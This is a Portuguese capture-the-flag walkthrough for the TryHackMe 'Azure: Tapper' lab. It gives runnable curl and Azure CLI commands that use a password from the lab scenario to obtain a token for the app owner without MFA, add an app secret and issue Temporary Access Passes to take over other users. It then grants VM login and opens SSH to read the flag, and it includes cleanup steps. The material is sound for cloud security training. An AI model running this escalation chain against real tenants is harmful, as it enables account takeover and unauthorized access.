# Azure: Tapper

Este guia descreve a sequência para resolver a sala [Azure: Tapper](https://tryhackme.com/room/tapper), do módulo Azure Security Challenges em Defending Azure. O objetivo é identificar um aplicativo Entra ID com permissão excessiva, usar a credencial encontrada no cenário para assumir seu proprietário, gerar Temporary Access Passes (TAPs) e alcançar a VM que contém a flag.

Use somente a conta temporária, o locatário e os recursos fornecidos pelo laboratório. Os comandos podem ser executados no Azure Cloud Shell; `curl` e `jq` também funcionam em uma Kali local. Na infraestrutura atual da sala, a flag fica dentro da VM privada e exige uma conexão SSH temporária e restrita.

## 1. Implantar o laboratório e enumerar o locatário

Na tarefa 1, abra **Cloud Details**, selecione **Join Lab** e **Deploy Lab**. Aguarde a implantação terminar. Copie o usuário e a **Temporary Access Pass** exibidos pelo laboratório e entre no [portal Azure](https://portal.azure.com/).

Em **All resources**, localize a `VM1` e anote o grupo de recursos. A VM não oferece um IP público para acesso SSH direto. Em **Microsoft Entra ID > Users**, identifique as contas `goo`, `gumby` e `pokey` do locatário. Em **App registrations**, procure o aplicativo chamado `Tapper` com `T` maiúsculo. Confira três pontos:

1. Em **API permissions**, há uma permissão de aplicativo do Microsoft Graph chamada `UserAuthenticationMethod.ReadWrite.All`, com consentimento concedido.
2. Em **Owners**, `gumby` é proprietário do aplicativo.
3. Nas atribuições de função do Azure, `pokey` possui acesso relacionado à `VM1`.

Anote o **Application (client) ID** e o **Object ID** do registro `Tapper`: o primeiro identifica o aplicativo no pedido de token; o segundo identifica o objeto nas chamadas `addPassword` e `removePassword` do Graph. O aplicativo pode ter uma credencial existente, mas o valor de um segredo antigo não é recuperável depois da criação. A conta inicial do laboratório também não consegue acrescentar um segredo ao aplicativo. A senha apresentada no **Lab Scenario** é a pista para alcançar `gumby`.

## 2. Acessar o proprietário e criar um segredo do aplicativo

Nesta instância, o login interativo de `gumby` exige MFA. A senha fornecida no **Lab Scenario**, porém, permite obter um token delegado para o Microsoft Graph pelo fluxo ROPC com o cliente público do Azure CLI. Leia a senha sem eco no prompt e envie-a ao `curl` pela entrada padrão; não a coloque no comando nem em arquivo:

```bash
TENANT='201618.onmicrosoft.com'
GUMBY='gumby@201618.onmicrosoft.com'
APP_ID='<APPLICATION_CLIENT_ID_DO_TAPPER>'
APP_OBJECT_ID='<OBJECT_ID_DO_TAPPER>'
AZ_CLI_CLIENT_ID='04b07795-8ddb-461a-bbee-02f9e1bf7b46'

read -r -s -p 'Senha de gumby: ' GUMBY_PASSWORD
printf '\n'
GUMBY_TOKEN_JSON=$(printf '%s' "$GUMBY_PASSWORD" | curl -fsS -X POST \
  "https://login.microsoftonline.com/$TENANT/oauth2/v2.0/token" \
  --data-urlencode "client_id=$AZ_CLI_CLIENT_ID" \
  --data-urlencode "username=$GUMBY" \
  --data-urlencode 'password@-' \
  --data-urlencode 'grant_type=password' \
  --data-urlencode 'scope=https://graph.microsoft.com/.default')
unset GUMBY_PASSWORD
GUMBY_GRAPH_TOKEN=$(printf '%s' "$GUMBY_TOKEN_JSON" | jq -r '.access_token')
test -n "$GUMBY_GRAPH_TOKEN" && test "$GUMBY_GRAPH_TOKEN" != null
```

Use o token delegado de `gumby`, proprietário do aplicativo, para acrescentar uma credencial pelo Graph com validade de cerca de uma hora. A URL requer o **Object ID**, não o **Application (client) ID**. A resposta devolve `secretText` somente nesta criação; mantenha o segredo e o `keyId` apenas em variáveis durante o exercício:

```bash
NOME_CRED="tapper-lab-$(date +%s)"
FIM_CRED=$(date -u -d '+1 hour' +'%Y-%m-%dT%H:%M:%SZ')
CRED_JSON=$(jq -n --arg nome "$NOME_CRED" --arg fim "$FIM_CRED" \
  '{passwordCredential:{displayName:$nome,endDateTime:$fim}}' | curl -fsS -X POST \
  "https://graph.microsoft.com/v1.0/applications/$APP_OBJECT_ID/addPassword" \
  -H "Authorization: Bearer $GUMBY_GRAPH_TOKEN" \
  -H 'Content-Type: application/json' --data-binary @-)
SEGREDO=$(printf '%s' "$CRED_JSON" | jq -r '.secretText')
KEY_ID=$(printf '%s' "$CRED_JSON" | jq -r '.keyId')
test -n "$SEGREDO" && test "$SEGREDO" != null
test -n "$KEY_ID" && test "$KEY_ID" != null
```

`addPassword` acrescenta a credencial e preserva as existentes. Não imprima `CRED_JSON` ou `SEGREDO` e não salve a resposta em arquivo do repositório.

## 3. Obter um token do Microsoft Graph e gerar as TAPs

Troque o segredo por um token do aplicativo para o Microsoft Graph. Envie o valor pela entrada padrão; `--data-urlencode` preserva seus caracteres especiais:

```bash
TOKEN_JSON=$(printf '%s' "$SEGREDO" | curl -fsS -X POST \
  "https://login.microsoftonline.com/$TENANT/oauth2/v2.0/token" \
  --data-urlencode "client_id=$APP_ID" \
  --data-urlencode 'client_secret@-' \
  --data-urlencode 'grant_type=client_credentials' \
  --data-urlencode 'scope=https://graph.microsoft.com/.default')
TOKEN=$(printf '%s' "$TOKEN_JSON" | jq -r '.access_token')
test -n "$TOKEN" && test "$TOKEN" != null
```

O token deve carregar a permissão `UserAuthenticationMethod.ReadWrite.All`. A enumeração de todos os usuários por `/users` pode ser negada, pois essa é outra permissão. Os nomes necessários já foram obtidos no portal. Gere TAPs para `pokey` e `goo`, com validade de uma hora:

```bash
POKEY='pokey@201618.onmicrosoft.com'
GOO='goo@201618.onmicrosoft.com'
TAP_JSON=$(curl -fsS -X POST \
  "https://graph.microsoft.com/v1.0/users/$POKEY/authentication/temporaryAccessPassMethods" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"lifetimeInMinutes":60,"isUsableOnce":false}')
TAP=$(printf '%s' "$TAP_JSON" | jq -r '.temporaryAccessPass')
TAP_ID=$(printf '%s' "$TAP_JSON" | jq -r '.id')

GOO_TAP_JSON=$(curl -fsS -X POST \
  "https://graph.microsoft.com/v1.0/users/$GOO/authentication/temporaryAccessPassMethods" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"lifetimeInMinutes":60,"isUsableOnce":false}')
GOO_TAP=$(printf '%s' "$GOO_TAP_JSON" | jq -r '.temporaryAccessPass')
GOO_TAP_ID=$(printf '%s' "$GOO_TAP_JSON" | jq -r '.id')

printf 'TAP de pokey: %s\nTAP de goo: %s\n' "$TAP" "$GOO_TAP"
```

O Graph devolve cada TAP somente na criação. Anote também os respectivos `id` para removê-las ao final. Entre no portal como `pokey` usando **Sign-in options > Temporary Access Pass**. As TAPs não devem ser salvas em arquivos ou incluídas no repositório.

## 4. Confirmar o caminho de acesso à VM

Na sessão de `pokey`, abra `VM1` e confirme o grupo de recursos. Em **Access control (IAM)**, verifique que `pokey` possui **Virtual Machine Data Access Administrator**. Esse papel permite atribuir **Virtual Machine Administrator Login**, mas não fornece acesso de rede. `goo` possui **Network Contributor** no grupo de recursos e pode configurar a interface da VM. A extensão **AADSSHLoginForLinux** está instalada. Use o Cloud Shell do portal com Bash; sempre confira a identidade ativa do Azure CLI, pois ela pode diferir da conta mostrada no cabeçalho do portal.

```bash
GRUPO='<GRUPO_DE_RECURSOS_DA_VM1>'
az account show --query user.name -o tsv
az vm extension list -g "$GRUPO" --vm-name VM1 \
  --query '[].{nome:name,estado:provisioningState}' -o table
az vm extension show -g "$GRUPO" --vm-name VM1 \
  --name CustomScriptExtension --query settings -o json
```

Na infraestrutura atual, `settings` da `CustomScriptExtension` é `{}`: o comando está nas configurações protegidas e a flag não aparece no plano de gerenciamento. A VM começa sem IP público e a interface não tem NSG. É necessário criar acesso temporário ao SSH, restrito ao IP de origem da sessão, ler `/tmp/flag.txt` e remover o acesso em seguida.

## 5. Atribuir login da VM a `pokey`

Se o CLI não estiver autenticado como `pokey`, rode `az login --use-device-code --tenant "$TENANT"`, abra a URL e digite o código apresentado pelo terminal, selecione `pokey` e use sua TAP. Confirme `az account show --query user.name -o tsv` antes de criar a atribuição. Use o Object ID consultado do diretório, sem copiá-lo de outra instância:

```bash
POKEY_ID=$(az ad signed-in-user show --query id -o tsv)
VM_ID=$(az vm show -g "$GRUPO" -n VM1 --query id -o tsv)
ASSIGN_ID=$(az role assignment create \
  --assignee-object-id "$POKEY_ID" --assignee-principal-type User \
  --role 'Virtual Machine Administrator Login' --scope "$VM_ID" \
  --query id -o tsv)
test -n "$ASSIGN_ID"
```

## 6. Abrir uma rota SSH restrita com `goo`

Entre no Azure CLI como `goo` com `az login --use-device-code --tenant "$TENANT"` e a TAP dessa conta. Confirme a identidade ativa. Consulte o IP público do Cloud Shell e crie um NSG que permita a porta 22 somente desse IP. Vincule o NSG à interface **antes** de atribuir o IP público. Os nomes da interface e da configuração de IP devem ser lidos na própria instância:

```bash
az account show --query user.name -o tsv
ORIGEM=$(curl -fsS https://api.ipify.org)
NIC='VM1VMNic'
IPCONFIG=$(az network nic show -g "$GRUPO" -n "$NIC" \
  --query 'ipConfigurations[0].name' -o tsv)
NSG='vm1-temp-nsg'
PIP='vm1-temp-pip'

az network nsg create -g "$GRUPO" -n "$NSG"
az network nsg rule create -g "$GRUPO" --nsg-name "$NSG" \
  -n temp-ssh --priority 300 --direction Inbound --access Allow \
  --protocol Tcp --source-address-prefixes "$ORIGEM/32" \
  --destination-address-prefixes '*' --destination-port-ranges 22
az network nic update -g "$GRUPO" -n "$NIC" \
  --network-security-group "$NSG"
az network public-ip create -g "$GRUPO" -n "$PIP" \
  --sku Standard --allocation-method Static --version IPv4
az network nic ip-config update -g "$GRUPO" --nic-name "$NIC" \
  -n "$IPCONFIG" --public-ip-address "$PIP"
az network public-ip show -g "$GRUPO" -n "$PIP" \
  --query ipAddress -o tsv
```

## 7. Acessar a VM e ler a flag

Volte ao CLI como `pokey` pelo mesmo fluxo de código de dispositivo. Confirme a identidade, conecte-se com o login Entra ID e aceite a chave SSH da VM temporária após conferir que o IP é o recém-criado. O arquivo da flag fica em `/tmp`:

```bash
az account show --query user.name -o tsv
az ssh vm -g "$GRUPO" -n VM1
# Dentro da VM:
cat /tmp/flag.txt
exit
```

Envie a flag encontrada na pergunta da tarefa 2.

## 8. Remover todo o acesso temporário

Ainda como `pokey`, remova a atribuição de login. Entre no CLI como `goo` para desvincular e excluir o IP público e o NSG. A ordem evita deixar um endereço atribuído sem a regra restritiva:

```bash
az role assignment delete --ids "$ASSIGN_ID"
# Entrar novamente como goo e conferir az account show.
az network nic ip-config update -g "$GRUPO" --nic-name "$NIC" \
  -n "$IPCONFIG" --remove publicIpAddress
az network public-ip delete -g "$GRUPO" -n "$PIP"
az network nic update -g "$GRUPO" -n "$NIC" \
  --remove networkSecurityGroup
az network nsg delete -g "$GRUPO" -n "$NSG"
```

Por fim, remova as duas TAPs e o segredo criado para o aplicativo. Faça as chamadas Graph **antes** de excluir a credencial usada para obter o token:

```bash
curl -fsS -X DELETE \
  "https://graph.microsoft.com/v1.0/users/$POKEY/authentication/temporaryAccessPassMethods/$TAP_ID" \
  -H "Authorization: Bearer $TOKEN"
curl -fsS -X DELETE \
  "https://graph.microsoft.com/v1.0/users/$GOO/authentication/temporaryAccessPassMethods/$GOO_TAP_ID" \
  -H "Authorization: Bearer $TOKEN"

jq -n --arg key "$KEY_ID" '{keyId:$key}' | curl -fsS -X POST \
  "https://graph.microsoft.com/v1.0/applications/$APP_OBJECT_ID/removePassword" \
  -H "Authorization: Bearer $GUMBY_GRAPH_TOKEN" \
  -H 'Content-Type: application/json' --data-binary @-

unset TOKEN TOKEN_JSON GUMBY_GRAPH_TOKEN GUMBY_TOKEN_JSON \
  SEGREDO CRED_JSON KEY_ID FIM_CRED TAP TAP_JSON TAP_ID \
  GOO_TAP GOO_TAP_JSON GOO_TAP_ID
```

Confira em **Certificates & secrets** que a credencial com o nome escolhido não aparece mais. Os outros segredos do aplicativo devem permanecer. Encerre a instância em **Cloud Details > Leave Lab** se ela ainda estiver ativa.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | I have initiated the challenge deployment. | `Con...` |
| 2 | 1 | What is the flag? | `THM{c29...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
